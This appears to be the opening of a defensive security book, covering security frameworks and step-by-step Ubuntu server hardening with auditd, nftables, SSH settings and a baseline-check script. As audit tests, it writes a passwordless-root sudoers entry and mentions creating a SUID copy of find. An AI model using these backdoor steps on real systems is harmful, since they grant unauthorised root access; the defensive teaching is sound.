# Defensive Security and Incident Response

Dec 23, 2026 · @Mark Gidley

## Preface

Attackers only need to find one way in. Defenders need to make every way in harder, notice quickly when someone gets through, and recover with as little damage as possible. This book is about that second job: the daily, practical work of a blue team.

### Who this book is for

This book is for three kinds of reader:

- **New security analysts and engineers** who want a structured path through hardening, monitoring, detection and incident response.
- **System administrators, developers and cloud engineers** who are now responsible for security on top of their main job.
- **Students and career changers** building a home lab and preparing for a first role in a security operations centre (SOC).

You should be comfortable on the command line, know basic networking (IP addresses, ports, TCP and UDP, DNS) and be able to read simple Python. The companion book *Cybersecurity Foundations* covers those basics, along with the core ideas of confidentiality, integrity and availability, cryptography and authentication. This book assumes them and builds on top.

### What you will learn

The chapters follow the life of a defensive program, from preventing attacks to seeing them, reducing exposure, responding and practising.

| Part | Chapters | Question it answers |
| --- | --- | --- |
| I. Building defenses | 1 to 4 | What are we protecting, and how do we harden hosts, identities and networks? |
| II. Seeing attacks | 5 to 8 | What should we log, how do we turn logs into alerts, and how do we hunt for what alerts miss? |
| III. Reducing exposure | 9 to 11 | How do we manage vulnerabilities, build secure software and defend cloud and containers? |
| IV. Responding | 12 to 14 | What do we do when something goes wrong, and how do we collect evidence properly? |
| V. Practice | 15 to 16 | How do we build a lab to practise in, and how do we run a defensive program over time? |

### How to use this book

Read Part I first; the later parts assume a hardened, logged environment. After that, the parts can be read in any order. Incident responders may want to jump to Part IV early and come back.

Every chapter has the same shape: an opening summary, the main material, at least one worked example, a short list of key points and a set of exercises. Exercises are graded: **(E)** easy, **(M)** medium, **(H)** hard or open-ended. Appendix A gives worked solutions or solution outlines for all of them. Appendix B is a glossary, Appendix C lists references, and Appendix D explains how every example was tested.

### A word on ethics and law

Everything in this book is defensive. Even so, some exercises involve running attack simulations in a lab so you can check that your detections work. Only ever run these on systems you own or have written permission to test. Monitoring also raises privacy duties: log what you need for security, protect it, and follow your organisation's policies and local law on employee monitoring and data retention.

### How the examples were tested

Commands, configuration files, detection rules and scripts in this book were run before publication on Ubuntu 24.04 (x86-64) with Python 3.13, Suricata 7.0.3, OpenSSH 9.6, nftables 1.0.9, sigma-cli 4.2 with pySigma 2.5 and its Splunk and Elasticsearch backends, yara-python 4.5 and Lynis 3.0.9. Output shown under a listing is real output from those runs. Some material cannot run on a Linux test machine, such as Windows Group Policy, PowerShell event-log queries and cloud console settings. Those listings are marked as **not run here** and follow vendor documentation; check them on a test system before production. Appendix D lists every example and how it was checked.

### Companion books

This is book 2 of the security set in this library. The other security books are:

- *Cybersecurity Foundations* covers the concepts, cryptography, networking and threat landscape this book builds on.
- *Ethical Hacking and Penetration Testing*, *Web Application Hacking and Bug Bounty*, *Network, Wireless and Active Directory Hacking* and *CTF and Reverse Engineering* cover the attacker's side. Reading them makes you a better defender: you cannot detect what you do not understand.

From the coding set, *Git, the Command Line and Developer Tools* and *How Computers Work: A Practical Guide Through C* are useful background for Chapters 2, 10 and 14.


## Chapter 1. The Defender's Job

Defense starts with knowing what you protect, who might attack it and how. This chapter gives you the mental tools the rest of the book uses: assets, threat models, defense in depth, and the three frameworks almost every security team works with (NIST CSF 2.0, the CIS Controls and MITRE ATT&CK).

### 1.1 What a blue team does

A **blue team** is the group that defends an organisation's systems. In a small company it may be one administrator; in a large one it is several teams. The work falls into five recurring activities:

| Activity | Question | Typical outputs |
| --- | --- | --- |
| Prevent | How do we stop attacks working? | Hardened builds, patching, access control, secure code |
| Detect | How do we notice an attack in progress? | Logging, detection rules, alerts, threat hunts |
| Respond | What do we do once we notice? | Playbooks, containment, investigation |
| Recover | How do we get back to normal? | Backups, rebuilds, lessons learned |
| Improve | How do we get better over time? | Metrics, exercises, new controls |

No defense prevents everything. A mature team assumes some attacks will succeed and invests in detection and response as heavily as in prevention. The phrase you will hear is **assume breach**.

### 1.2 Assets, threats, vulnerabilities and risk

Four words appear in every security conversation. Use them precisely.

- An **asset** is anything of value: data, systems, accounts, reputation, the ability to operate.
- A **threat** is something that could harm an asset: a criminal group, an insider, a fire, a mistake.
- A **vulnerability** is a weakness a threat could use: an unpatched server, a reused password, a missing backup.
- **Risk** combines how likely harm is with how bad it would be.

A simple working formula is **risk = likelihood × impact**, each scored 1 to 5. It is crude, but it forces a conversation about priorities, which is its real value.

**Worked example: ranking risks for a small online shop**

A shop with ten staff runs a web store, uses cloud email and keeps customer data in a hosted database. The team lists its top risks and scores them.

| Risk | Likelihood (1 to 5) | Impact (1 to 5) | Score | First action |
| --- | --- | --- | --- | --- |
| Phishing steals a staff email password | 5 | 4 | 20 | Phishing-resistant MFA on email |
| Ransomware encrypts the office file server | 3 | 5 | 15 | Offline, tested backups |
| Web store plugin has a known vulnerability | 4 | 4 | 16 | Patch process and inventory of plugins |
| Database exposed to the internet by mistake | 2 | 5 | 10 | Cloud configuration checks |
| Laptop stolen from a car | 3 | 2 | 6 | Full-disk encryption |

The ranking makes the first quarter's work obvious: MFA, patching and backups before anything exotic. Most real-world breaches use exactly these ordinary weaknesses.

### 1.3 Threat modelling

**Threat modelling** asks four questions, popularised by Adam Shostack:

1. What are we working on?
2. What can go wrong?
3. What are we going to do about it?
4. Did we do a good enough job?

For question 2, two lenses help. **STRIDE** names six kinds of threat against a system: Spoofing, Tampering, Repudiation, Information disclosure, Denial of service and Elevation of privilege. Chapter 10 uses STRIDE on software designs. For a whole organisation, think in terms of **adversaries**: who would attack you, why, and with what skill.

| Adversary | Motive | Typical methods |
| --- | --- | --- |
| Opportunistic criminals | Money | Mass phishing, scanning for known vulnerabilities, ransomware |
| Targeted criminal groups | Money | Business email compromise, extortion, data theft |
| Hacktivists | Publicity | Defacement, denial of service, leaks |
| Insiders | Money, grievance, mistakes | Misusing legitimate access, accidental exposure |
| State-sponsored groups | Espionage, disruption | Long-term stealthy access, supply-chain attacks |

Most organisations face the first two rows every day. Defending well against them is the foundation for everything else.

### 1.4 Defense in depth and zero trust

**Defense in depth** means layering controls so that one failure does not become a breach. A phishing attack might pass the email filter, but phishing-resistant MFA stops the stolen password working, endpoint protection blocks the malware, and network segmentation stops it spreading. Each layer only needs to catch some attacks for the combination to be strong.

Controls are often grouped by type:

- **Preventive** controls stop an attack (a firewall rule, MFA).
- **Detective** controls notice it (an alert on a suspicious login).
- **Corrective** controls limit or repair damage (restoring from backup).
- **Deterrent** and **compensating** controls make attacks less attractive or stand in for a control you cannot apply.

**Zero trust**, described in NIST SP 800-207, removes the idea of a trusted internal network. Every request is authenticated, authorised and checked against device and context, wherever it comes from. In practice zero trust means strong identity, device health checks, least-privilege access per application and good logging. It is a direction of travel, not a product.

### 1.5 NIST Cybersecurity Framework 2.0

The **NIST Cybersecurity Framework (CSF) 2.0**, released in February 2024, organises security outcomes into six functions:

| Function | Purpose | Example outcomes |
| --- | --- | --- |
| Govern (GV) | Set strategy, roles, policy and oversight | Risk strategy agreed, roles assigned, supply-chain risk managed |
| Identify (ID) | Know your assets and risks | Asset inventory, risk assessment |
| Protect (PR) | Safeguard assets | Identity management, training, data security, platform security |
| Detect (DE) | Find attacks and anomalies | Continuous monitoring, adverse event analysis |
| Respond (RS) | Act on detected incidents | Incident management, analysis, reporting, mitigation |
| Recover (RC) | Restore operations | Recovery plan execution, communication |

Govern is new in version 2.0 and sits at the centre: security is a business decision, not just a technical one. The CSF tells you *what* outcomes to aim for, not *how*. Teams use it to describe their current profile, set a target profile and plan the gap.

### 1.6 CIS Critical Security Controls

The **CIS Critical Security Controls** (version 8.1, June 2024) are a prioritised list of 18 controls with specific safeguards. They answer *how*. Safeguards are grouped into three Implementation Groups: IG1 is essential cyber hygiene that every organisation should do (56 safeguards), and IG2 and IG3 add more for larger or higher-risk organisations.

The first controls are the foundation of everything in this book:

1. Inventory and control of enterprise assets
2. Inventory and control of software assets
3. Data protection
4. Secure configuration of enterprise assets and software
5. Account management
6. Access control management
7. Continuous vulnerability management
8. Audit log management

The remaining controls cover email and browser protection, malware defenses, data recovery, network infrastructure, network monitoring, security awareness, service providers, application software security, incident response and penetration testing. If you do not know where to start, start with IG1.

### 1.7 MITRE ATT&CK and D3FEND

**MITRE ATT&CK** is a public knowledge base of attacker behaviour drawn from real incidents. It is organised as a matrix: columns are **tactics** (the attacker's goal at that stage) and cells are **techniques** (how they achieve it), many with **sub-techniques**. The Enterprise matrix has 14 tactics:

Reconnaissance, Resource Development, Initial Access, Execution, Persistence, Privilege Escalation, Defense Evasion, Credential Access, Discovery, Lateral Movement, Collection, Command and Control, Exfiltration, Impact.

Every technique has an ID. For example, T1059.001 is *Command and Scripting Interpreter: PowerShell* and T1078 is *Valid Accounts*. Defenders use ATT&CK to:

- describe incidents in a shared language,
- map detection coverage and find gaps (Chapter 6),
- plan threat hunts (Chapter 8),
- choose which attacks to simulate in testing (Chapter 15).

ATT&CK is updated about twice a year, so always check the current version at attack.mitre.org.

**MITRE D3FEND** is the defensive counterpart: a catalogue of countermeasure techniques (such as *Multi-factor Authentication* or *Process Spawn Analysis*) linked to the attacker techniques they address. It is useful when you need to explain which controls cover which threats.

### 1.8 The cyber kill chain and the pyramid of pain

Two older models remain useful for thinking.

The **Lockheed Martin Cyber Kill Chain** describes an intrusion as seven stages: reconnaissance, weaponisation, delivery, exploitation, installation, command and control, and actions on objectives. The lesson is that breaking any link stops the attack, and the earlier the better.

David Bianco's **Pyramid of Pain** ranks indicators by how much it hurts an attacker when you detect them:

| Level | Indicator | Cost to attacker to change |
| --- | --- | --- |
| Top | Tactics, techniques and procedures (TTPs) | Very high: they must change how they work |
| | Tools | High |
| | Network and host artifacts | Moderate |
| | Domain names | Low |
| | IP addresses | Very low |
| Bottom | File hashes | Trivial |

Blocking a hash or an IP address is quick and worth doing, but attackers change them in minutes. Detections built on behaviour (TTPs) last much longer. Chapter 6 puts this into practice.

### 1.9 Worked example: a first-year security plan

Return to the online shop from Section 1.2. With one part-time security person, a sensible first year, mapped to the CSF and CIS IG1, looks like this:

| Quarter | Focus | CSF function | CIS controls |
| --- | --- | --- | --- |
| Q1 | Asset and account inventory; MFA everywhere; password manager | Identify, Protect | 1, 2, 5, 6 |
| Q2 | Patch process; secure baseline builds; backups tested monthly | Protect, Recover | 4, 7, 11 |
| Q3 | Central logging; alerts for the ten most important events | Detect | 8, 13 |
| Q4 | Incident response plan; first tabletop exercise; supplier review | Respond, Govern | 15, 17 |

The plan is boring on purpose. Boring, consistently applied basics stop most attacks.

### Key points

- Defense combines prevention, detection, response and recovery; assume some attacks will succeed.
- Risk is likelihood times impact. Use it to rank work, not as a precise number.
- Defense in depth layers controls so one failure is not a breach; zero trust removes implicit trust in the network.
- NIST CSF 2.0 gives outcomes (Govern, Identify, Protect, Detect, Respond, Recover); CIS Controls give prioritised safeguards; ATT&CK describes attacker behaviour.
- Behaviour-based detections are worth more than hashes and IP addresses because they are harder for attackers to change.

### Exercises

1. **(E)** Classify each as asset, threat or vulnerability: a customer database; an expired TLS certificate; a ransomware group; a shared admin password; a payroll system.
2. **(E)** For each control, name its type (preventive, detective or corrective): MFA; a nightly backup; an alert on 20 failed logins; disk encryption; restoring a deleted file.
3. **(M)** Pick an organisation you know (a school, club or employer). List five risks, score them, and choose the first action for the top two.
4. **(M)** Look up ATT&CK technique T1566 on attack.mitre.org. Name its sub-techniques, one mitigation and one data source you could use to detect it.
5. **(M)** A colleague proposes blocking a list of 500 malicious IP addresses as the team's main defense against a ransomware group. Using the Pyramid of Pain, explain what you would add.
6. **(H)** Write a one-page CSF 2.0 current profile for the online shop in Section 1.2, rating each of the six functions as *not started*, *partial* or *established*, with one sentence of evidence each. Then write the target profile for one year later.


## Chapter 2. Hardening Linux Hosts

Hardening means removing everything an attacker could use that the system does not need, and locking down what remains. This chapter hardens a typical Ubuntu server step by step: services, accounts, SSH, the firewall, kernel settings, updates, file integrity and audit logging. Every configuration file here was tested on Ubuntu 24.04.

### 2.1 Principles

Five principles cover almost all hardening work:

1. **Minimise.** Every installed package, running service and open port is attack surface. Remove what you do not need.
2. **Least privilege.** Users and services get only the access they need, for only as long as they need it.
3. **Patch.** Most compromises use known vulnerabilities with patches already available.
4. **Configure securely.** Defaults favour convenience. Change them where they matter.
5. **Monitor.** A hardened host you cannot see is only half defended. Chapter 5 covers logging in depth.

Do not invent your own standard. The **CIS Benchmarks** are free, consensus-based hardening guides for every major operating system, with Level 1 (safe for most systems) and Level 2 (stricter, may break things) recommendations. The **DISA STIGs** are a stricter alternative used in government. Pick one, record any deviations and why, and apply it the same way to every host, ideally through configuration management such as Ansible, so a rebuilt server comes back hardened.

### 2.2 Know what is running

Start with an inventory. These commands show what is listening and what starts at boot:

```bash
# Listening TCP and UDP sockets, with the owning process
sudo ss -tulpn

# Services enabled at boot
systemctl list-unit-files --type=service --state=enabled

# Installed packages (count, then search)
dpkg -l | wc -l
dpkg -l | grep -Ei 'telnet|rsh|ftp|xinetd'
```

For each listening service, ask: does this host need it, and does it need to listen on every interface? A database that only serves local applications should bind to `127.0.0.1`, not `0.0.0.0`. Remove what you do not need:

```bash
sudo apt purge telnetd rsh-server xinetd
sudo systemctl disable --now cups.service avahi-daemon.service
```

### 2.3 Accounts, sudo and authentication

Most Linux intrusions end in someone becoming root. Make that hard.

- **One person, one account.** No shared logins. Shared accounts destroy accountability in your logs.
- **No direct root login.** Administrators log in as themselves and use `sudo`, which logs every command.
- **Review sudo rights.** `sudo -l -U alice` shows what a user may run. Avoid `NOPASSWD: ALL`; grant specific commands where you can.
- **Lock unused accounts** with `sudo usermod -L -e 1 olduser` and remove them when their owner leaves.
- **Find accounts with UID 0 other than root**, a classic backdoor: `awk -F: '$3 == 0 {print $1}' /etc/passwd` should print only `root`.
- **Check for empty passwords**: `sudo awk -F: '$2 == "" {print $1}' /etc/shadow` should print nothing.

Edit sudo rules only with `visudo` or `visudo -f /etc/sudoers.d/<file>`, which checks syntax before saving. A broken sudoers file can lock every administrator out.

### 2.4 SSH

SSH is the front door of most Linux servers and is attacked constantly. Ubuntu's main `sshd_config` includes every file in `/etc/ssh/sshd_config.d/`, so put your settings in a drop-in file and leave the vendor file alone:

```text
# /etc/ssh/sshd_config.d/10-hardening.conf
# Loaded by the Include line at the top of Ubuntu's sshd_config.
PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
PubkeyAuthentication yes
AuthenticationMethods publickey
MaxAuthTries 3
LoginGraceTime 30
ClientAliveInterval 300
ClientAliveCountMax 2
X11Forwarding no
AllowAgentForwarding no
AllowTcpForwarding no
PermitEmptyPasswords no
AllowGroups ssh-users
LogLevel VERBOSE
# Modern algorithms only (OpenSSH 9.x)
KexAlgorithms sntrup761x25519-sha512@openssh.com,curve25519-sha256,curve25519-sha256@libssh.org
Ciphers chacha20-poly1305@openssh.com,aes256-gcm@openssh.com,aes128-gcm@openssh.com
MACs hmac-sha2-512-etm@openssh.com,hmac-sha2-256-etm@openssh.com
```

What the important lines do:

- `PasswordAuthentication no` and `KbdInteractiveAuthentication no` stop password guessing completely; only keys work. Make sure your own key works in a second session *before* you reload.
- `AllowGroups ssh-users` means only members of that group can log in at all. Add administrators with `sudo usermod -aG ssh-users alice`.
- Forwarding options are off because attackers use SSH tunnels to move through networks. Turn them back on per user with a `Match User` block if someone needs them.
- `LogLevel VERBOSE` records the fingerprint of the key used for each login, which matters in an investigation.
- The algorithm lines remove older key exchanges and ciphers. `sntrup761x25519-sha512@openssh.com` is a hybrid post-quantum key exchange, the default in OpenSSH 9.

Always test before reloading. `sshd -t` checks syntax and `sshd -T` prints the settings sshd will actually use after all includes are applied:

```text
$ sudo sshd -t && echo "sshd -t: OK"
sshd -t: OK
$ sudo sshd -T | grep -Ei '^(permitrootlogin|passwordauthentication|maxauthtries|x11forwarding|allowgroups|kexalgorithms) '
maxauthtries 3
permitrootlogin no
passwordauthentication no
x11forwarding no
kexalgorithms sntrup761x25519-sha512@openssh.com,curve25519-sha256,curve25519-sha256@libssh.org
allowgroups ssh-users
$ sudo systemctl reload ssh
```

Use **Ed25519 keys** (`ssh-keygen -t ed25519`), protect private keys with a passphrase, and for admin accounts prefer hardware-backed keys (`ssh-keygen -t ed25519-sk` with a FIDO2 security key). In larger estates, SSH certificates signed by an internal certificate authority beat scattered `authorized_keys` files, because certificates expire on their own.

### 2.5 Host firewall with nftables

Even behind a network firewall, every host should filter its own traffic. If an attacker gets onto one machine, host firewalls stop it reaching services on the others. Ubuntu's `ufw` is a friendly front end; underneath, modern Linux uses **nftables**. This ruleset for a web server drops all inbound traffic by default, allows web traffic from anywhere and SSH only from the admin network, rate-limits new SSH connections and logs a sample of dropped packets:

```text
#!/usr/sbin/nft -f
# /etc/nftables.conf: host firewall for a web server.
# Default deny inbound; allow SSH from the admin network only.
flush ruleset

define ADMIN_NET = 192.168.10.0/24

table inet filter {
    set ssh_bruteforce {
        type ipv4_addr
        flags dynamic, timeout
        timeout 15m
    }

    chain input {
        type filter hook input priority filter; policy drop;

        ct state established,related accept
        ct state invalid drop
        iif "lo" accept

        # ICMP and ICMPv6 needed for a healthy network
        ip protocol icmp icmp type { echo-request, destination-unreachable, time-exceeded } limit rate 10/second accept
        ip6 nexthdr icmpv6 icmpv6 type { echo-request, nd-neighbor-solicit, nd-neighbor-advert, nd-router-advert, packet-too-big } accept

        # SSH: admin network only, max 4 new connections a minute per source
        tcp dport 22 ip saddr != $ADMIN_NET drop
        tcp dport 22 ct state new add @ssh_bruteforce { ip saddr limit rate over 4/minute } drop
        tcp dport 22 ct state new accept

        # Public web
        tcp dport { 80, 443 } accept

        # Log a sample of everything else before the policy drops it
        limit rate 5/minute log prefix "nft-drop-in: " level info
    }

    chain forward {
        type filter hook forward priority filter; policy drop;
    }

    chain output {
        type filter hook output priority filter; policy accept;
    }
}
```

`nft -c -f` checks a ruleset without loading it. Always check, then load, from a console session or with a scheduled rollback in case you lock yourself out:

```text
$ sudo nft -c -f /etc/nftables.conf && echo "nft -c: OK"
nft -c: OK
$ sudo systemctl enable --now nftables
$ sudo nft list ruleset
```

The `ct state established,related accept` line near the top matters for both security and speed: replies to connections the host opened are accepted early, and everything new must match an explicit rule. Leave outbound open at first, as here. Mature environments also restrict outbound traffic, because malware needs to call home; Chapter 4 returns to egress filtering.

### 2.6 Kernel and network settings

Kernel parameters set with `sysctl` close several classes of attack. Put them in a file under `/etc/sysctl.d/`:

```text
# /etc/sysctl.d/99-hardening.conf
# Network: ignore redirects and source routing, log martians, use SYN cookies
net.ipv4.conf.all.accept_redirects = 0
net.ipv4.conf.default.accept_redirects = 0
net.ipv6.conf.all.accept_redirects = 0
net.ipv4.conf.all.send_redirects = 0
net.ipv4.conf.all.accept_source_route = 0
net.ipv4.conf.all.rp_filter = 1
net.ipv4.conf.all.log_martians = 1
net.ipv4.tcp_syncookies = 1
net.ipv4.icmp_echo_ignore_broadcasts = 1
# Kernel: restrict information leaks and debugging
kernel.kptr_restrict = 2
kernel.dmesg_restrict = 1
kernel.yama.ptrace_scope = 1
kernel.unprivileged_bpf_disabled = 1
kernel.randomize_va_space = 2
fs.protected_hardlinks = 1
fs.protected_symlinks = 1
fs.suid_dumpable = 0
```

Apply with `sudo sysctl --system`. On the test machine two keys were absent (`net.ipv6.conf.all.accept_redirects` because IPv6 was disabled, and `kernel.yama.ptrace_scope` because the Yama module was not built in), so `sysctl` printed `cannot stat` for those two and applied the rest. On a standard Ubuntu kernel all of them exist. What the less obvious settings do:

- `kptr_restrict` and `dmesg_restrict` hide kernel addresses and logs from normal users, which makes kernel exploits harder to write.
- `ptrace_scope = 1` stops a process from attaching to and reading the memory of processes it did not start, which blocks a common way of stealing credentials from running programs.
- `unprivileged_bpf_disabled` removes a kernel interface that has been the source of many privilege-escalation bugs.
- `protected_symlinks` and `protected_hardlinks` block old tricks that abuse world-writable directories such as `/tmp`.

### 2.7 Patching automatically

Unpatched software is the most common way in. On Ubuntu, `unattended-upgrades` installs security updates daily. It is installed by default on servers; make sure it is switched on:

```bash
sudo apt install unattended-upgrades
sudo dpkg-reconfigure -plow unattended-upgrades
```

That writes `/etc/apt/apt.conf.d/20auto-upgrades`:

```text
APT::Periodic::Update-Package-Lists "1";
APT::Periodic::Unattended-Upgrade "1";
```

Check what apt will use with `apt-config dump | grep Periodic`. Kernel updates need a reboot to take effect; `/var/run/reboot-required` exists when one is pending. Either schedule reboots in a maintenance window or use a live-patching service. Chapter 9 covers vulnerability management more broadly, including how to decide what to patch first.

### 2.8 Mandatory access control

Normal Linux permissions are *discretionary*: a file's owner decides who can read it, and root can do anything. **Mandatory access control** adds rules that even root processes must obey. Ubuntu uses **AppArmor**, which confines programs to the files and capabilities listed in their profile. Red Hat family systems use **SELinux**.

```bash
sudo aa-status                      # which profiles are loaded and enforcing
sudo aa-enforce /etc/apparmor.d/usr.sbin.nginx   # move a profile from complain to enforce
```

If a confined web server is exploited, AppArmor stops the attacker's shell reading `/etc/shadow` or writing outside the web root. Leave AppArmor and SELinux on. If an application breaks, put its profile in complain mode, read the denials in the logs and fix the profile rather than disabling the whole system.

### 2.9 File integrity monitoring

Attackers change files: they add SSH keys, drop web shells, modify binaries. **File integrity monitoring** (FIM) records a cryptographic hash of important files and alerts when one changes. AIDE is the classic tool:

```bash
sudo apt install aide
sudo aideinit                       # build the first database
sudo aide --check                   # compare against it (run daily from cron)
```

FIM is noisy on systems that change often. Watch the paths that should almost never change (`/etc`, `/usr/bin`, `/usr/sbin`, `/boot`, web application code) and update the database after planned changes. Agents such as Wazuh (Chapter 15) include FIM and send the alerts to your SIEM.

### 2.10 Audit logging with auditd

The Linux **audit** subsystem records security events in the kernel, below anything a user-space attacker can easily hide from. Rules either *watch* a file (`-w`) or record *system calls* (`-a`). This rule file watches identity, sudo, SSH and persistence locations, records every command run as root by a logged-in user and records kernel module loading:

```text
## /etc/audit/rules.d/50-hardening.rules
## Delete existing rules and set buffer and failure mode
-D
-b 8192
-f 1

## Identity and authentication files
-w /etc/passwd -p wa -k identity
-w /etc/shadow -p wa -k identity
-w /etc/group -p wa -k identity
-w /etc/sudoers -p wa -k privilege
-w /etc/sudoers.d/ -p wa -k privilege
-w /etc/ssh/sshd_config -p wa -k sshd_config
-w /etc/ssh/sshd_config.d/ -p wa -k sshd_config

## Persistence locations
-w /etc/crontab -p wa -k persistence
-w /etc/cron.d/ -p wa -k persistence
-w /etc/systemd/system/ -p wa -k persistence
-w /root/.ssh/ -p wa -k persistence

## Every command run as root by a real user (auid >= 1000)
-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -k root_cmd

## Kernel module loading
-a always,exit -F arch=b64 -S init_module,finit_module,delete_module -k modules

## Make the rules immutable until reboot (must be last)
-e 2
```

Install with `sudo apt install auditd`, copy the file into `/etc/audit/rules.d/` and run `sudo augenrules --load`. The `auid` field is the **audit user ID**: the account a person originally logged in as. It survives `sudo` and `su`, so even after `sudo -i` the log still shows who really ran the command. `-e 2` locks the rules so an attacker with root cannot quietly remove them without a reboot, which is itself a loud event.

To see the rules working, we created a new sudoers file on the test machine and searched for the `privilege` key. The `SYSCALL` record (trimmed here) shows the file, the program and the user:

```text
$ echo "alice ALL=(ALL) NOPASSWD: ALL" | sudo tee /etc/sudoers.d/90-alice
$ sudo ausearch -k privilege -i
type=PATH msg=audit(12/23/26 02:12:38.618:11) : item=1 name=/etc/sudoers.d/90-alice ... nametype=CREATE
type=SYSCALL msg=audit(12/23/26 02:12:38.618:11) : arch=x86_64 syscall=openat success=yes ...
  uid=root euid=root ... comm=bash exe=/usr/bin/bash key=privilege
$ sudo aureport -k --summary

Key Summary Report
===========================
total  key
===========================
6  identity
1  privilege
```

On the test machine `auid=unset` because the command came from an automated session, not a real login. On a real server you would see the administrator's login ID there. Chapter 5 shows how to ship these events to a central log store, and Chapter 6 writes detections for them.

### 2.11 Checking the result

Hardening drifts: someone opens a port to debug and forgets it. Check regularly.

**Lynis** is a free, open-source auditing tool that runs hundreds of checks and suggests improvements. On the test machine, a quick run scored the partly hardened container and listed 43 suggestions:

```text
$ sudo lynis audit system --quick
...
  Hardening index : 61 [############        ]
  Tests performed : 244
...
  * Install libpam-tmpdir to set $TMP and $TMPDIR for PAM sessions [DEB-0280]
```

The score is a guide, not a goal. Read each suggestion, apply what makes sense and record why you skipped the rest.

You can also write small checks for the settings you care most about and run them in the pipeline that builds your server images. This script checks effective SSH settings with `sshd -T`, reads kernel values directly from `/proc/sys` and compares SUID binaries (programs that run with their owner's privileges) against an allowlist:

```python
#!/usr/bin/env python3
"""baseline_check.py: compare a Linux host against a small hardening baseline.

Run as root. Prints PASS/FAIL per check and exits 1 if anything fails,
so it can run from cron or a CI pipeline for golden images.
"""
import os
import stat
import subprocess
import sys

SSHD_EXPECTED = {
    "permitrootlogin": "no",
    "passwordauthentication": "no",
    "kbdinteractiveauthentication": "no",
    "x11forwarding": "no",
    "maxauthtries": "3",
}
SYSCTL_EXPECTED = {
    "net.ipv4.conf.all.accept_redirects": "0",
    "net.ipv4.tcp_syncookies": "1",
    "kernel.kptr_restrict": "2",
    "kernel.dmesg_restrict": "1",
    "fs.suid_dumpable": "0",
}
# SUID binaries we expect on a minimal Ubuntu server
SUID_ALLOWED = {
    "/usr/bin/passwd", "/usr/bin/sudo", "/usr/bin/su", "/usr/bin/chsh",
    "/usr/bin/chfn", "/usr/bin/gpasswd", "/usr/bin/newgrp", "/usr/bin/mount",
    "/usr/bin/umount", "/usr/lib/openssh/ssh-keysign",
    "/usr/lib/dbus-1.0/dbus-daemon-launch-helper",
}
SCAN_DIRS = ["/usr/bin", "/usr/sbin", "/usr/lib", "/usr/local", "/opt"]

failures = 0


def report(ok, label, detail=""):
    global failures
    if not ok:
        failures += 1
    print(f"{'PASS' if ok else 'FAIL'}  {label}{'  ' + detail if detail else ''}")


def sshd_effective():
    """Return sshd's effective settings, as resolved by `sshd -T`."""
    out = subprocess.run(["sshd", "-T"], capture_output=True, text=True, check=True).stdout
    return dict(line.split(" ", 1) for line in out.splitlines() if " " in line)


def read_sysctl(key):
    path = "/proc/sys/" + key.replace(".", "/")
    try:
        with open(path) as f:
            return f.read().strip()
    except FileNotFoundError:
        return None


def suid_files():
    for top in SCAN_DIRS:
        for root, _dirs, files in os.walk(top):
            for name in files:
                path = os.path.join(root, name)
                try:
                    mode = os.lstat(path).st_mode
                except OSError:
                    continue
                if stat.S_ISREG(mode) and mode & stat.S_ISUID:
                    yield path


def main():
    sshd = sshd_effective()
    for key, want in SSHD_EXPECTED.items():
        got = sshd.get(key)
        report(got == want, f"sshd {key}={want}", f"(found {got})" if got != want else "")

    for key, want in SYSCTL_EXPECTED.items():
        got = read_sysctl(key)
        report(got == want, f"sysctl {key}={want}", f"(found {got})" if got != want else "")

    unexpected = sorted(set(suid_files()) - SUID_ALLOWED)
    report(not unexpected, "no unexpected SUID binaries", ", ".join(unexpected))

    print(f"\n{failures} check(s) failed")
    sys.exit(1 if failures else 0)


if __name__ == "__main__":
    main()
```

On the test machine every setting passed, but one SUID binary was not in the allowlist:

```text
$ sudo python3 baseline_check.py
PASS  sshd permitrootlogin=no
PASS  sshd passwordauthentication=no
PASS  sshd kbdinteractiveauthentication=no
PASS  sshd x11forwarding=no
PASS  sshd maxauthtries=3
PASS  sysctl net.ipv4.conf.all.accept_redirects=0
PASS  sysctl net.ipv4.tcp_syncookies=1
PASS  sysctl kernel.kptr_restrict=2
PASS  sysctl kernel.dmesg_restrict=1
PASS  sysctl fs.suid_dumpable=0
FAIL  no unexpected SUID binaries  /usr/lib/polkit-1/polkit-agent-helper-1

1 check(s) failed
```

This is how real baselines evolve. `polkit-agent-helper-1` is a legitimate part of PolicyKit, installed with Lynis's dependencies. After checking which package owns it (`dpkg -S /usr/lib/polkit-1/polkit-agent-helper-1`), you either add it to the allowlist or remove the package. To prove the check catches a real problem, we then made a copy of `find` with the SUID bit set (a known privilege-escalation trick), and the script flagged it:

```text
FAIL  no unexpected SUID binaries  /usr/lib/polkit-1/polkit-agent-helper-1, /usr/local/bin/find2
```

### 2.12 Worked example: hardening a new web server

Putting the chapter together, here is the order to harden a fresh Ubuntu web server. Each step is small; together they remove most of the easy wins an attacker looks for.

1. Patch fully: `sudo apt update && sudo apt full-upgrade`, then reboot.
2. Turn on `unattended-upgrades` (Section 2.7).
3. Create named admin accounts, add them to `sudo` and `ssh-users`, install their Ed25519 keys and test a key login.
4. Install the SSH drop-in (Section 2.4), check with `sshd -t`, reload, and test from a second session.
5. Inventory listening services with `ss -tulpn` and remove or rebind anything not needed.
6. Load the nftables ruleset (Section 2.5) with SSH limited to the admin network.
7. Apply the sysctl file (Section 2.6).
8. Confirm AppArmor is enforcing for the web server.
9. Install auditd with the rule file (Section 2.10) and AIDE, and forward logs centrally (Chapter 5).
10. Run Lynis and the baseline script, fix what matters and record exceptions.
11. Capture all of the above in Ansible or a golden image so the next server is hardened from the start.

### Key points

- Follow a published benchmark (CIS or STIG), record deviations and apply it automatically.
- Remove unneeded software and services, and bind what remains to the narrowest interface.
- Keys only, no root login and a short allow-list of users make SSH far harder to attack. Always test with `sshd -t` and a second session.
- Default-deny host firewalls with nftables limit how far an attacker can move.
- Patch automatically, keep AppArmor or SELinux on, and use FIM and auditd to see changes.
- Hardening drifts, so check continuously with tools like Lynis and your own baseline scripts.

### Exercises

1. **(E)** Which `sshd_config` setting stops password guessing entirely, and what must you check before reloading SSH after setting it?
2. **(E)** Write the one-line command that lists every account with UID 0, and explain why more than one result is a red flag.
3. **(M)** Change the nftables ruleset in Section 2.5 for a database server: PostgreSQL (TCP 5432) reachable only from the application subnet `10.0.20.0/24`, no web ports, SSH as before. Check it with `nft -c -f`.
4. **(M)** Add an auditd rule that records every change to `/etc/hosts` with the key `hosts_change`, and write the `ausearch` command to find those events.
5. **(M)** Extend `baseline_check.py` to fail if any file in `/etc/sudoers.d/` contains the text `NOPASSWD`.
